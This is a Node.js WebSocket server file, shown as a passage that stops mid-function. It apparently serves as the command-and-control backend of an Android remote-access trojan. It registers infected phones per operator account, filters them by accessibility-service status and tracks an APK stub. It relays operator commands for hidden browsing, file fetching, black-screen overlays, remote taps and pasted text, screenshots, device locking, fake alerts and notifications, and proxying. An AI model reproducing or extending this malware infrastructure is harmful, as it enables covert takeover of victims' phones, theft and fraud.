const { Console } = require("console");
const path = require("path");
const fs_sync = require("fs");
(function loadEnv() {
  const envPath = path.resolve(__dirname, "../../.env");
  if (!fs_sync.existsSync(envPath)) return;
  fs_sync.readFileSync(envPath, "utf8").split("\n").forEach((line) => {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith("#")) return;
    const idx = trimmed.indexOf("=");
    if (idx < 1) return;
    const key = trimmed.slice(0, idx).trim();
    const val = trimmed.slice(idx + 1).trim();
    if (!process.env[key]) process.env[key] = val;
  });
})();
const express = require("express");
const http = require("http");
const app = express();
const crypto = require("crypto");
const { URL } = require("url");


const WebSocket = require("ws");

const server = http.createServer(app);

const WS_PORT = Number(process.env.WS_PORT || 8080);
const WS_HOST = process.env.WS_HOST || "127.0.0.1";
const WS_MAX_MESSAGE_BYTES = Number(process.env.WS_MAX_MESSAGE_BYTES || 2 * 1024 * 1024);
const WS_MAX_CONNECTIONS = Number(process.env.WS_MAX_CONNECTIONS || 500);
const WS_MAX_CONNECTIONS_PER_IP = Number(process.env.WS_MAX_CONNECTIONS_PER_IP || 40);
const WS_MAX_MESSAGES_PER_MINUTE = Number(process.env.WS_MAX_MESSAGES_PER_MINUTE || 180);
const WS_SECURITY_AUDIT_LOG = process.env.WS_SECURITY_AUDIT_LOG || "ws_security_audit.log";
const WS_BLOCKED_ADMIN_SUBCOMMANDS = new Set(
  (process.env.WS_BLOCKED_ADMIN_SUBCOMMANDS || "OPENINJ,changefiles,Delete,delete,UNINSTALLAPP,DIAO,files,viewfile,fetch,cocu,srch")
    .split(",")
    .map((s) => String(s).trim())
    .filter(Boolean)
);

const wss = new WebSocket.Server({
  host: WS_HOST,
  port: WS_PORT,
  maxPayload: WS_MAX_MESSAGE_BYTES,
  perMessageDeflate: false
});
const SolrUsers = new Map();
const SolrMobs = new Map();
const wsToPhoneId = new Map();
const ipConnectionCounts = new Map();
// 记录设备状态： key = phoneId, value = { lastPing: 时间戳 }
const DeviceStatus = new Map();
const idf_admin = "slr_panel";
const idf_adminsend = "slr_panelsend";
const idf_client = "Slr_client";

const Alert_info = "Alert_info";
const Alert_success = "Alert_success";
// 引入 fs 模块
const fs = require('fs');
const WS_ADMIN_TOKEN = process.env.WS_ADMIN_TOKEN || "";
const WS_SUPER_EMAIL_HASH = process.env.WS_SUPER_EMAIL_HASH || "";
const APK_STUB_PATH = process.env.APK_STUB_PATH || "/var/www/html/private/apkstub/apkstub.zip";
const WS_DEVICE_AUTH_TOKEN = process.env.WS_DEVICE_AUTH_TOKEN || "";
const WS_ENFORCE_BLOCKLIST = String(process.env.WS_ENFORCE_BLOCKLIST || "false").toLowerCase() === "true";
const WS_ALLOWED_ORIGINS = new Set(
  (process.env.WS_ALLOWED_ORIGINS || "")
    .split(",")
    .map((s) => String(s).trim())
    .filter(Boolean)
);

function normalizeRemoteAddress(address) {
  if (!address) return "";
  if (address.startsWith("::ffff:")) {
    return address.slice(7);
  }
  return address;
}

function isPrivateNetworkIp(address) {
  const ip = normalizeRemoteAddress(address);
  if (!ip) return false;
  if (ip === "127.0.0.1" || ip === "::1") return true;
  if (ip.startsWith("10.")) return true;
  if (ip.startsWith("192.168.")) return true;
  if (/^172\.(1[6-9]|2\d|3[0-1])\./.test(ip)) return true;
  return false;
}

function isAuthorizedAdminMessage(data, remoteIp) {
  const candidate = extractAuthCandidate(data);
  // If token configured, require it for all admin/control calls.
  if (WS_ADMIN_TOKEN) {
    const expected = WS_ADMIN_TOKEN;
    const a = Buffer.from(candidate, "utf8");
    const b = Buffer.from(expected, "utf8");
    if (a.length !== b.length || a.length === 0) return false;
    return crypto.timingSafeEqual(a, b);
  }
  // Backward-compatible fallback: only accept admin calls from private networks.
  return isPrivateNetworkIp(remoteIp);
}

function safeTimingEqual(expected, provided) {
  const a = Buffer.from(String(expected || ""), "utf8");
  const b = Buffer.from(String(provided || ""), "utf8");
  if (a.length !== b.length || a.length === 0) return false;
  return crypto.timingSafeEqual(a, b);
}

function extractAuthCandidate(data) {
  if (!data || typeof data !== "object") return "";
  return String(data.authToken || data.ws_token || data.panel_key || data.token || "");
}

function extractDeviceAuthCandidate(data) {
  if (!data || typeof data !== "object") return "";
  return String(data.deviceKey || data.device_key || data.dk || data.token || "");
}

function isAllowedOrigin(origin) {
  if (WS_ALLOWED_ORIGINS.size === 0) {
    return true;
  }
  if (!origin || String(origin).trim() === "") {
    return true;
  }
  return WS_ALLOWED_ORIGINS.has(String(origin));
}

function auditSecurityEvent(eventType, detail = {}) {
  try {
    const payload = {
      ts: new Date().toISOString(),
      eventType,
      ...detail
    };
    fs.appendFileSync(WS_SECURITY_AUDIT_LOG, `${JSON.stringify(payload)}\n`, "utf8");
  } catch {
    // Keep websocket service alive even if logging fails.
  }
}

function sanitizeLogField(str) {
  if (!str || typeof str !== 'string') return '';
  return str.replace(/[\r\n\t\x00-\x1f\x7f]/g, '_').substring(0, 500);
}

function getOpenDeviceSocket(phoneId) {
  const socket = SolrMobs.get(phoneId);
  if (!socket) return null;
  if (socket.readyState !== WebSocket.OPEN) return null;
  return socket;
}

// 捕获未处理的异常
process.on('uncaughtException', (err) => {
  // 打印错误信息到终端
  console.error('未捕获的异常：', err);

  // 写入错误信息到文件
  const errorMessage = `未捕获的异常：${err.message}\n堆栈信息：${err.stack}\n\n`;
  fs.appendFileSync('error_log.txt', errorMessage, 'utf8'); // 将错误信息追加到 error_log.txt 文件
});



wss.on("connection", (ws, request) => {
  if (wss.clients.size > WS_MAX_CONNECTIONS) {
    ws.close(1013, "Server busy");
    return;
  }

  const remoteIp = normalizeRemoteAddress(ws._socket?.remoteAddress || "");
  const currentIpConnections = ipConnectionCounts.get(remoteIp) || 0;
  if (currentIpConnections >= WS_MAX_CONNECTIONS_PER_IP) {
    auditSecurityEvent("blocked_ip_connection_limit", { remoteIp, currentIpConnections });
    ws.close(1008, "Too many connections from IP");
    return;
  }
  ipConnectionCounts.set(remoteIp, currentIpConnections + 1);

  const origin = request?.headers?.origin || "";
  if (!isAllowedOrigin(origin)) {
    auditSecurityEvent("blocked_origin", { remoteIp, origin });
    ipConnectionCounts.set(remoteIp, Math.max((ipConnectionCounts.get(remoteIp) || 1) - 1, 0));
    ws.close(1008, "Origin not allowed");
    return;
  }

  let urlToken = "";
  let urlDeviceKey = "";
  try {
    console.log("[URL-DEBUG] request.url=" + (request?.url || "EMPTY"));
    const reqUrl = request?.url || "/";
    const parsed = new URL(reqUrl, "ws://localhost");
    urlToken = parsed.searchParams.get("authToken")
      || parsed.searchParams.get("token")
      || parsed.searchParams.get("ws_token")
      || "";
    urlDeviceKey = parsed.searchParams.get("dk") || "";
  } catch {
    urlToken = "";
    urlDeviceKey = "";
  }
  ws.authToken = urlToken;
  ws.deviceKey = urlDeviceKey;
  ws.msgWindowStart = Date.now();
  ws.msgCount = 0;

  // WebSocket 连接建立后，处理消息
  ws.on("message", (message) => {
    try {
      const nowTs = Date.now();
      if (nowTs - ws.msgWindowStart >= 60000) {
        ws.msgWindowStart = nowTs;
        ws.msgCount = 0;
      }
      ws.msgCount += 1;
      if (ws.msgCount > WS_MAX_MESSAGES_PER_MINUTE) {
        auditSecurityEvent("blocked_rate_limit", { remoteIp, count: ws.msgCount });
        ws.close(1008, "Too many messages");
        return;
      }

      if (Buffer.byteLength(message) > WS_MAX_MESSAGE_BYTES) {
        auditSecurityEvent("blocked_payload_too_large", { remoteIp, bytes: Buffer.byteLength(message) });
        ws.close(1009, "Message too large");
        return;
      }

      let data;
      try {
        data = JSON.parse(message); // 尝试解析消息
      } catch (error) {
        console.warn("Failed to parse message:", error);
        return;  // 如果消息无法解析，跳过处理
      }

      if (!data.authToken && ws.authToken) {
        data.authToken = ws.authToken;
      }

      if (data.itype === "w_pnl") data.itype = "slr_panel";
      if (data.itype === "w_cmd") data.itype = "slr_panelsend";

      const isAdminChannel = data.itype === idf_admin
        || data.itype === idf_adminsend
        || data.itype === "slr_panel"
        || data.itype === "slr_panelsend";
      const isAdminQuery = data.subc === "checkphone";

      if ((isAdminChannel || isAdminQuery) && !isAuthorizedAdminMessage(data, remoteIp)) {
        auditSecurityEvent("blocked_admin_unauthorized", { remoteIp, itype: data.itype || "", subc: data.subc || "", pid: data.pid || "" });
        console.warn(`Blocked unauthorized admin websocket request from ${remoteIp || "unknown_ip"}`);
        ws.send(JSON.stringify({ type: "error", msg: "unauthorized" }));
        return;
      }

      if (data.itype === "Slr_client" && WS_DEVICE_AUTH_TOKEN) {
        console.log("[AUTH-DEBUG] WS_DEVICE_AUTH_TOKEN=" + WS_DEVICE_AUTH_TOKEN + " deviceKey=" + ws.deviceKey + " extractCandidate=" + extractDeviceAuthCandidate(data));
        const deviceCandidate = extractDeviceAuthCandidate(data) || ws.deviceKey || "";
        if (!safeTimingEqual(WS_DEVICE_AUTH_TOKEN, deviceCandidate)) {
          auditSecurityEvent("blocked_device_unauthorized", { remoteIp, pid: data.pid || "" });
          console.warn(`Blocked unauthorized device websocket request from ${remoteIp || "unknown_ip"}`);
          ws.send(JSON.stringify({ type: "error", msg: "device_unauthorized" }));
          return;
        }
      }

      if (WS_ENFORCE_BLOCKLIST && isAdminChannel && typeof data.subc === "string" && WS_BLOCKED_ADMIN_SUBCOMMANDS.has(data.subc)) {
        auditSecurityEvent("blocked_admin_command", { remoteIp, itype: data.itype || "", subc: data.subc, pid: data.pid || "" });
        console.warn(`Blocked dangerous admin command '${data.subc}' from ${remoteIp || "unknown_ip"}`);
        ws.send(JSON.stringify({ type: "error", msg: "command_blocked" }));
        return;
      }

      if (isAdminChannel) {
        auditSecurityEvent("admin_command_allowed", { remoteIp, itype: data.itype || "", subc: data.subc || "", pid: data.pid || "" });
      }

      if (data.pid) {
        const phoneId = data.pid;  // 获取设备标识符 phoneId
        if (!phoneId) {
          console.log("Received message without valid phoneId, skipping.");
          return;
        }


        if (data.itype === "Slr_client") {
          ws.clientType = "phone";

          if (ws.boundPid && ws.boundPid !== phoneId) {
            auditSecurityEvent("pid_mismatch", { remoteIp, boundPid: ws.boundPid, claimedPid: phoneId });
            ws.send(JSON.stringify({ type: "error", msg: "pid_mismatch" }));
            return;
          }
          if (!ws.boundPid) {
            ws.boundPid = phoneId;
          }

          const existingWs = SolrMobs.get(phoneId);
          if (!existingWs || existingWs.readyState !== WebSocket.OPEN) {
            SolrMobs.set(phoneId, ws);
            wsToPhoneId.set(ws, phoneId);
            console.log(`Stored new WebSocket for phone with phoneId: ${phoneId}`);
          } else if (existingWs !== ws) {
            SolrMobs.set(phoneId, ws);
            wsToPhoneId.set(ws, phoneId);
            console.log(`Replaced WebSocket for phone with phoneId: ${phoneId}`);
          }

          // ✅ 新增：初始化心跳时间，防止被误删
          if (!DeviceStatus.has(String(phoneId).trim())) {
            DeviceStatus.set(String(phoneId).trim(), { lastPing: Date.now() });
          }

          // 处理 ping
          if (data.subc === "ping") {
            const params = new URLSearchParams(data.msg);
            const phoneInfo = {};

            for (const [key, value] of params.entries()) {
              phoneInfo[key] = value;
            }

            const deviceData = {
              lastPing: Date.now(),
              ...phoneInfo
            };

            // 存储（保留已下发的 user_email）
            const pingKey = String(phoneInfo.phone_id || phoneId).trim();
            const existing = DeviceStatus.get(pingKey);
            if (existing && existing._reassigned) {
              // 设备已被下发，保留新的 user_email
              deviceData.user_email = existing.user_email;
              deviceData._reassigned = true;
            }
            DeviceStatus.set(pingKey, deviceData);

            // 打印刚存进去的内容
            // console.log("保存的设备信息:", deviceData);

            // 如果要看看整个 Map 里所有设备：
            // console.log("当前所有设备:", Array.from(DeviceStatus.entries()));



            // DeviceStatus.set(String(phoneId).trim(), {
            //   lastPing: Date.now(),   // 时间戳
            //   lastMsg: data.msg       // 消息内容
            // });
          }
        }


        // 处理来自网页端的连接请求（slr_panel）
        if (data.itype === "slr_panel") {
          ws.clientType = "web";     // 🔑 标记这是网页端

          if (data.subc === "join") {
            // 存储新的网页端 WebSocket 连接
            if (!SolrUsers.has(phoneId)) {
              SolrUsers.set(phoneId, new Set());
            }

            SolrUsers.get(phoneId).add(ws);
            wsToPhoneId.set(ws, phoneId);
            console.log(`Stored new WebSocket for web with phoneId: ${phoneId}`);
          } else if (data.subc === "out") {
            // 处理 WebSocket 断开连接（来自网页端）
            const phoneSocketMob = SolrMobs.get(phoneId);  // 获取设备端 WebSocket
            if (phoneSocketMob && phoneSocketMob.readyState === WebSocket.OPEN) {
              const json_out = {
                type: "out",
                pid: phoneId,
              };
              try {
                phoneSocketMob.send(JSON.stringify(json_out));  // 向设备端发送“退出”命令
              } catch (err) {
                console.warn(`Failed to send 'out' command to phone ${phoneId}:`, err);
              }
            }
          } else if (data.subc === "ping") {
            const MobReciver = SolrMobs.get(phoneId);
            const deviceInfo = DeviceStatus.get(String(phoneId).trim());

            // 状态映射表
            const stateMap = {
              0: "CONNECTING",
              1: "OPEN",
              2: "CLOSING",
              3: "CLOSED"
            };

            // 格式化时间函数
            const formatTime = (ts) => {
              if (!ts) return null;
              const d = new Date(ts);
              const pad = (n) => String(n).padStart(2, "0");
              return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ` +
                `${pad(d.getHours())}:${pad(d.getMinutes())}:${pad(d.getSeconds())}`;
            };

            const response = {
              type: "statusBatch",
              pid: phoneId,
              serverToPhone: MobReciver ? stateMap[MobReciver.readyState] : "UNKNOWN",
              lastPing: deviceInfo ? formatTime(deviceInfo.lastPing) : null,
              // ✅ 直接带上整个设备信息
              phoneInfo: deviceInfo || {}
            };
            ws.send(JSON.stringify(response)); // 发回给前端
          }
          else if (data.subc === "disag") {
            SolrMobs.delete(phoneId);  // 删除设备端连接
            if (phoneId) {
              if (SolrUsers.has(phoneId)) {
                SolrUsers.get(phoneId).delete(ws);
                if (SolrUsers.get(phoneId).size === 0) {
                  SolrUsers.delete(phoneId);
                }
              }
              wsToPhoneId.delete(ws);
              DeviceStatus.delete(String(phoneId).trim());
            }
          }

        }

        // 处理来自设备端的其他命令
        handleDeviceCommands(data, ws, phoneId);
      } else if (data.subc === "checkphone") {
        if (data.email) {
          let phones = [];

          if (WS_SUPER_EMAIL_HASH && data.email === WS_SUPER_EMAIL_HASH) {
            DeviceStatus.forEach((device) => {
              if (device.phone_id && String(device.phone_id).trim() !== "") {
                phones.push(device);
              }
            });
          } else {
            DeviceStatus.forEach((device) => {
              if (device.user_email === data.email) {
                if (!device.phone_id || String(device.phone_id).trim() === "") return;
                if (device.hasOwnProperty("display") && device.display !== "" && Number(device.display) === 0) return;
                phones.push(device);
              }
            });
          }

          // ⚡ 应用 filters
          const filters = data.filters || {};
          phones = phones.filter((device) => {
            // ✅ 先把 install_date 转换一下
            if (device.install_date) {
              device.install_date = normalizeDigits(device.install_date); // 转换成标准数字
            }

            if (filters.user_email && String(filters.user_email).trim() !== "") {
              const encFilter = encryptEmail(String(filters.user_email).trim()); // ✅ 加密
              if (device.user_email !== encFilter) {
                return false;
              }
            }
            if (filters.phone_name && !String(device.phone_name || "").includes(filters.phone_name)) {
              return false;
            }
            if (filters.country && !String(device.country || "").includes(filters.country)) {
              return false;
            }
            if (filters.model && !String(device.model || "").includes(filters.model)) {
              return false;
            }
            if (filters.accessibility !== undefined && filters.accessibility !== "") {
              if (String(device.accessibility) !== String(filters.accessibility)) {
                return false;
              }
            }
            if (filters.install_date && !String(device.install_date || "").includes(filters.install_date)) {
              return false;
            }
            return true;
          });

          // 📌 排序：install_date 降序 + phone_id 升序
          phones.sort((a, b) => {
            const da = parseDateSafe(a.install_date);
            const db = parseDateSafe(b.install_date);
            if (db !== da) return db - da;
            return String(a.phone_id || "").localeCompare(String(b.phone_id || ""), "en", { numeric: true });
          });

          // 📌 分页
          const page = Number(data.page) || 1;
          const pageSize = Number(data.pageSize) || 10;
          const total = phones.length;
          const pageCount = Math.ceil(total / pageSize);

          const start = (page - 1) * pageSize;
          const end = start + pageSize;
          let pagedPhones = phones.slice(start, end);

          // 超管查看时，解密 user_email 显示明文账号
          if (WS_SUPER_EMAIL_HASH && data.email === WS_SUPER_EMAIL_HASH) {
            pagedPhones = pagedPhones.map(d => ({
              ...d,
              user_email: decryptEmail(d.user_email)
            }));
          }

          // 📌 文件修改时间（总是返回）
          const filePath = APK_STUB_PATH;
          let fileLastModified = null;
          try {
            if (fs.existsSync(filePath)) {
              const stats = fs.statSync(filePath);
              fileLastModified = stats.mtime.toISOString();
            }
          } catch (err) {
            console.error("读取文件修改时间失败:", err);
          }

          // 📌 返回给前端
          ws.send(JSON.stringify({
            type: "checkphone",
            list: pagedPhones,   // 可能为空 []
            total,
            pageCount,
            page,
            pageSize,
            fileLastModified     // ⚡ 即使 total = 0 也返回
          }));

        }
      } else if (data.subc === "reassign") {
        // 设备下发：用原始用户名查数据库真实 email → 更新 DeviceStatus
        const targetPhoneId = String(data.phone_id || "").trim();
        const encryptedInput = String(data.new_email || "").trim();
        const rawUsername = String(data.raw_username || "").trim();
        if (targetPhoneId && (encryptedInput || rawUsername)) {
          const deviceData = DeviceStatus.get(targetPhoneId);
          if (!deviceData) {
            ws.send(JSON.stringify({ type: "reassign", status: "fail", message: "Device not found" }));
            return;
          }

          // 优先用前端传来的原始用户名，否则尝试解密
          let lookupName = rawUsername || decryptEmail(encryptedInput);
          if (!lookupName || lookupName === encryptedInput) {
            lookupName = rawUsername || encryptedInput;
          }
          console.log(`[REASSIGN] phoneId=${targetPhoneId} rawUsername=${rawUsername} lookupName=${lookupName}`);

          // 用 PHP CLI 查数据库拿真实 email
          const { exec } = require("child_process");
          const safeName = lookupName.replace(/[^a-zA-Z0-9@._\-]/g, "");
          const phpScript = path.resolve(__dirname, "../../private/cli_get_email.php");
          const cmd = `php "${phpScript}" "${safeName}"`;

          exec(cmd, (err, stdout, stderr) => {
            let realEmail = "";
            let errMsg = err ? err.message : "none";
            const output = (stdout || "").trim();

            if (output.startsWith("OK:")) {
                realEmail = output.substring(3).trim();
            } else {
                errMsg = output || errMsg;
            }

            console.log(`[REASSIGN-DB] lookupName=${safeName} realEmail=${realEmail} err=${errMsg}`);

            if (realEmail && realEmail.length > 5 && output.startsWith("OK:")) {
              const oldEmail = deviceData.user_email;
              deviceData.user_email = realEmail;
              deviceData._reassigned = true;
              DeviceStatus.set(targetPhoneId, deviceData);
              console.log(`[REASSIGN] SUCCESS: ${oldEmail} → ${realEmail}`);

              ws.send(JSON.stringify({
                type: "reassign",
                status: "success",
                phone_id: targetPhoneId,
                message: "Device reassigned to " + safeName
              }));
            } else {
              console.error(`[REASSIGN] User not found: ${safeName}`);
              ws.send(JSON.stringify({ type: "reassign", status: "fail", message: "User not found: " + safeName }));
            }
          });
        } else {
          ws.send(JSON.stringify({ type: "reassign", status: "fail", message: "phone_id and new_email required" }));
        }
      }



    } catch (error) {
      console.error("Error handling message:", error);
    }
  });
  ws.on("error", (err) => {
    const phoneId = wsToPhoneId.get(ws);
    console.error(`[ERROR] WebSocket错误 phoneId=${phoneId || "unknown"} type=${ws.clientType || "unknown"}: ${err.message}`);
  });

  // 关闭时的清理逻辑
  ws.on("close", (code, reason) => {
    const reasonStr = reason ? reason.toString() : "";
    console.log(`[CLOSE-DEBUG] code=${code} reason=${reasonStr} clientType=${ws.clientType || "unknown"} ip=${remoteIp}`);
    ipConnectionCounts.set(remoteIp, Math.max((ipConnectionCounts.get(remoteIp) || 1) - 1, 0));
    if ((ipConnectionCounts.get(remoteIp) || 0) === 0) {
      ipConnectionCounts.delete(remoteIp);
    }

    const phoneId = wsToPhoneId.get(ws);

    if (!phoneId) return;

    if (ws.clientType === "phone") {
      wsToPhoneId.delete(ws);
      if (SolrMobs.get(phoneId) === ws) {
        SolrMobs.delete(phoneId);
        // 不立即删除 DeviceStatus，让定时器在 PING_TIMEOUT 后再清理
        // 这样短暂断开重连不会导致设备从列表消失
        console.log(`[CLOSE] 手机端断开，SolrMobs已清理，DeviceStatus保留 phoneId=${phoneId}`);
      } else {
        console.log(`[CLOSE] 旧手机连接断开，新连接仍有效 phoneId=${phoneId}`);
      }
    } else if (ws.clientType === "web") {
      // 网页端断开 → 清理网页端数据
      if (SolrUsers.has(phoneId)) {
        SolrUsers.get(phoneId).delete(ws);
        if (SolrUsers.get(phoneId).size === 0) {
          SolrUsers.delete(phoneId);
        }
      }
      wsToPhoneId.delete(ws);
      console.log(`[CLOSE] 网页端断开，已清理 phoneId=${phoneId}`);
    }
  });
});



const PING_TIMEOUT = 300 * 1000;  
const CHECK_INTERVAL = 45 * 1000;
const probes = new Map();

setInterval(() => {
  const now = Date.now();
  const toDelete = [];

  for (const [phoneId, wsConn] of SolrMobs.entries()) {
    const key = String(phoneId).trim();
    const deviceData = DeviceStatus.get(key);

    // 1. 已关闭的连接 → 直接清理
    if (!wsConn || wsConn.readyState === WebSocket.CLOSED) {
      toDelete.push(key);
      continue;
    }

    // 2. 超时未 ping
    if (deviceData && now - (deviceData.lastPing || 0) > PING_TIMEOUT) {
      const probeInfo = probes.get(key);

      if (!probeInfo) {
        // 第一次探测
        try {
          const jsonData = {
            type: "connected",
            kdate: Date.now()
          };
          wsConn.send(JSON.stringify(jsonData));
          probes.set(key, { time: now, count: 1 });
          console.log(`[探测] 向 phoneId=${key} 发送第1次探测`);
        } catch {
          toDelete.push(key);
        }
      } else {
        // 每10秒发送一次探测，直到连接恢复正常
        if (now - probeInfo.time >= 10000) {
          try {
            const jsonData = {
              type: "connected",
              kdate: Date.now()
            };
            wsConn.send(JSON.stringify(jsonData));
            probes.set(key, { time: now, count: probeInfo.count + 1 });
            console.log(`[探测] 向 phoneId=${key} 发送第 ${probeInfo.count + 1} 次探测`);
          } catch {
            toDelete.push(key);
          }
        }
      }
    } else {
      // 正常 → 清除探测记录
      probes.delete(key);
    }
  }

  // 3. 执行清理（只清 SolrMobs，不删 DeviceStatus）
  for (const key of toDelete) {
    try {
      const wsConn = SolrMobs.get(key);
      if (wsConn && wsConn.readyState !== WebSocket.CLOSED) {
        wsConn.close();
      }
      SolrMobs.delete(key);
      probes.delete(key);
      console.log(`[定时清理] 移除失效连接 phoneId=${key}，DeviceStatus保留`);
    } catch { }
  }

  // 4. 清理孤立的 DeviceStatus（SolrMobs 中已无连接且超过 PING_TIMEOUT）
  for (const [key, deviceData] of DeviceStatus.entries()) {
    if (!SolrMobs.has(key) && deviceData.lastPing && now - deviceData.lastPing > PING_TIMEOUT) {
      DeviceStatus.delete(key);
      probes.delete(key);
      console.log(`[孤立清理] DeviceStatus超时移除 phoneId=${key}`);
    }
  }
}, CHECK_INTERVAL);


// 🔹 工具：把阿拉伯数字（٠١٢٣٤٥٦٧٨٩）转换成正常的 0-9
function normalizeDigits(str) {
  if (!str) return "";
  const arabicIndic = ["٠", "١", "٢", "٣", "٤", "٥", "٦", "٧", "٨", "٩"];
  let normalized = str;
  arabicIndic.forEach((d, i) => {
    const regex = new RegExp(d, "g");
    normalized = normalized.replace(regex, i);
  });
  return normalized;
}

// 🔹 工具：安全解析日期
function parseDateSafe(dateStr) {
  if (!dateStr) return 0;
  const normalized = normalizeDigits(String(dateStr).trim());
  const ts = Date.parse(normalized);
  return isNaN(ts) ? 0 : ts;
}


// 与 PHP 一致：AES-256-CBC + Base64
function encryptEmail(email) {
  const keyRaw = process.env.SECRET_KEY || "";
  const ivRaw = process.env.SECRET_IV || "";
  if (!keyRaw || !ivRaw) {
    return "__INVALID_EMAIL_FILTER__";
  }
  try {
    const key = Buffer.from(keyRaw);
    const iv = Buffer.from(ivRaw);
    const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
    let out = cipher.update(String(email), "utf8", "base64");
    out += cipher.final("base64");
    return out;
  } catch {
    return "__INVALID_EMAIL_FILTER__";
  }
}

// 解密 email（与 encryptEmail 对应）
function decryptEmail(encrypted) {
  const keyRaw = process.env.SECRET_KEY || "";
  const ivRaw = process.env.SECRET_IV || "";
  if (!keyRaw || !ivRaw || !encrypted) return encrypted;
  try {
    const key = Buffer.from(keyRaw);
    const iv = Buffer.from(ivRaw);
    const decipher = crypto.createDecipheriv("aes-256-cbc", key, iv);
    let out = decipher.update(String(encrypted), "base64", "utf8");
    out += decipher.final("utf8");
    return out;
  } catch {
    return encrypted; // 解密失败返回原值
  }
}

// Handle device commands and ensure proper connection
function handleDeviceCommands(data, ws, phoneId) {

  // 输出收到的命令类型和子命令
  const subcommand = data.subc;
  const itype = data.itype;
  const usercheck = data.usercheck;

  switch (itype) {
    case idf_admin:


      if (usercheck && usercheck.trim() !== "") {
        const fs = require("fs");
        const path = require("path");

        const filePath = path.join(__dirname, "mov_connect.txt");

        const now = new Date();
        const offsetTime = new Date(now.getTime() + 8 * 60 * 60 * 1000);
        const time = offsetTime.toISOString().replace('T', ' ').replace('Z', '');

        const safeCheck = sanitizeLogField(usercheck);
        const safePid = sanitizeLogField(phoneId);
        const line = `${safePid}\t${safeCheck}\t${time}\n`;

        fs.appendFile(filePath, line, (err) => {
          if (err) {
            console.error("写入 mov_check.txt 出错:", err);
          }
        });
      }

      const MobReciverr = getOpenDeviceSocket(phoneId); // ✅ 发给安卓
      if (!MobReciverr) {
        auditSecurityEvent("admin_target_offline", { phoneId, itype, subc: subcommand || "" });
        alertpanel(ws, "Target device offline", Alert_info);
        return;
      }

      // 处理面板命令
      switch (subcommand) {

        case "proxy":
          {
            const subcom = data.prxcom;

            let jsonData;
            switch (subcom) {
              case "ON":
                {
                  jsonData = {
                    type: "proxy",
                    subc: "1",
                  };
                }
                break;

              case "OFF":
                {
                  jsonData = {
                    type: "proxy",
                    subc: "0",
                  };
                }
                break;
              default:
                jsonData = null;
                break;
            }

            if (jsonData) {
              const msgdata = JSONIT(jsonData);

              MobReciverr.send(msgdata);
              alertpanel(ws, "Command Sent", Alert_success);
            } else {
              alertpanel(ws, "Unkown proxy command", Alert_info);
            }
          }
          break;
        case "brows": //browser
          {


            const subcom = data.btype; //h = hidden , n = normall
            let jsonData;
            switch (subcom) {
              case "h":
                {
                  const newstsate = data.bcom; //0 = stop or 1 = start or 3 = comand
                  const extradata = data.extdata || null; //bcom = 0 this be null,bcom = 1 this be starturl , bcom = 3 this be like text<:CS:>hello<:CS:>
                  jsonData = {
                    type: "brows",
                    subc: "h",
                    bcom: newstsate,
                    extdata: extradata,
                  };
                }
                break;

              case "n":
                {
                  const newstsate = data.ltype; //html base64 f or url u
                  const extradata = data.extdata || null; //link , or html as base64 ,
                  jsonData = {
                    type: "brows",
                    subc: "n",
                    ltype: newstsate,
                    extdata: extradata,
                  };
                }
                break;
              default:
                jsonData = null;
                break;
            }
            if (jsonData) {
              const msgdata = JSONIT(jsonData);

              MobReciverr.send(msgdata);
              //alertpanel(ws, "Command Sent", Alert_success);
            } else {
              alertpanel(ws, "Unkown browser command", Alert_info);
            }
          }
          break;
        case "fetch":
          {


            const fetchtype = data.ftype;
            const thepath = data.fpath ?? "";

            const jsonData = {
              type: "fetch",
              subc: fetchtype,
              extradata: thepath,
            };
            const msgdata = JSONIT(jsonData);

            MobReciverr.send(msgdata);
          }
          break;


        case "bc": //broadcast
          {
            const comand = data.comand;



            let thetitle = data.title;
            let themsg = data.msg;
            let tolunch = data.todo;
            let action = data.act; //action open link/app/nothing
            let actionnum = -1;
            if (action === "nothing") {
              actionnum = 0;
            } else if (action === "openApp") {
              actionnum = 1;
            } else if (action === "openLink") {
              actionnum = 2;
            } else {
              return;
            }

            switch (comand) {
              case "alert":
                {
                  let alertico = data.alertico;
                  const jsonData = {
                    type: "bc",
                    subc: "A",
                    thetitle: thetitle,
                    themsg: themsg,
                    toopen: tolunch,
                    theype: actionnum.toString(),
                    ico: alertico,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "notify":
                {
                  const jsonData = {
                    type: "bc",
                    subc: "N",
                    thetitle: thetitle,
                    themsg: themsg,
                    toopen: tolunch,
                    theype: actionnum.toString(),
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;

              default:
                break;
            }
          }
          break;
        case "screen":

          {
            // const mobpid = data.pid;
            const comand = data.comand;



            switch (comand) {
              case "block":
                {
                  const blockit = data.bstate; //0,1
                  const color = data.color; //0,1

                  const jsonData = {
                    type: "screen",
                    subc: "block",
                    blockstate: blockit,
                    color: color
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "paste":
                {
                  const texttopaste = data.txt;
                  const jsonData = {
                    type: "screen",
                    subc: "paste",
                    txt: texttopaste,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "mov":
                {

                  const mtype = data.movetype;
                  const points = data.poi;
                  const jsonData = {
                    type: "screen",
                    subc: "mov",
                    poi: points,
                    movetype: mtype,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "snap":
                {
                  //snap , 1 single , 0 multie
                  const stype = data.stype; //0,1
                  const jsonData = {
                    type: "screen",
                    subc: "snap",
                    snaptype: stype,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata); //send it frontend js
                }
                break;

              case "vol":
                {
                  //vol = Voluome , 1 up , 0 down
                  const vstate = data.volstate; //0,1
                  const jsonData = {
                    type: "screen",
                    subc: "vol",
                    volstate: vstate,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "kb":
                {
                  //kb = keyboard , 1 show , 0 hide
                  const newstate = data.kbstate; //0,1
                  const jsonData = {
                    type: "screen",
                    subc: "kb",
                    kbstate: newstate,
                  };
                  const msgdata = JSONIT(jsonData);

                  MobReciverr.send(msgdata);
                }
                break;
              case "L":
                {
                  //L = Lock , 1 lock , 0 unlock
                  const lockit = data.lockit; //0,1
                  const jsonData = {
                    type: "screen",
